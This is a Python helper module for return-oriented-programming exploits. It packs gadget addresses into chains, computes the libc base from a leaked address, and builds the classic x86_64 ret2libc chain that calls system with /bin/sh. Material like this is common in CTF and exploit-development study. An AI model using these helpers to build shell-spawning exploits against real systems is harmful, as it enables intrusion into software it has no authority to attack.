"""
Small ROP/ret2libc helpers: packing addresses into a chain, and the
classic "known libc leak -> compute other symbol address" offset math.
"""
from __future__ import annotations

from typing import Iterable


def pack(addr: int, word_size: int = 8, endian: str = "little") -> bytes:
    """Pack a single address as a pointer-sized word."""
    return addr.to_bytes(word_size, endian)


def build_chain(words: Iterable[int], word_size: int = 8, endian: str = "little") -> bytes:
    """Pack a sequence of gadget addresses / values into a raw ROP chain."""
    return b"".join(pack(w, word_size, endian) for w in words)


def libc_base_from_leak(leaked_addr: int, symbol_offset_in_libc: int) -> int:
    """
    Given a leaked runtime address of some libc symbol and that symbol's
    offset within libc (from `nm`/`readelf`/a libc database), compute the
    base address libc was loaded at.
    """
    return leaked_addr - symbol_offset_in_libc


def symbol_addr(libc_base: int, symbol_offset_in_libc: int) -> int:
    """Compute a libc symbol's runtime address once the base is known."""
    return libc_base + symbol_offset_in_libc


def ret2libc_chain(
    pop_rdi_ret: int,
    bin_sh_addr: int,
    system_addr: int,
    pad_before: int = 0,
) -> bytes:
    """
    Build the classic x86_64 ret2libc chain:
        [padding]
        pop_rdi_ret
        bin_sh_addr   (goes into rdi via the pop)
        system_addr
    """
    body = build_chain([pop_rdi_ret, bin_sh_addr, system_addr])
    return b"A" * pad_before + body
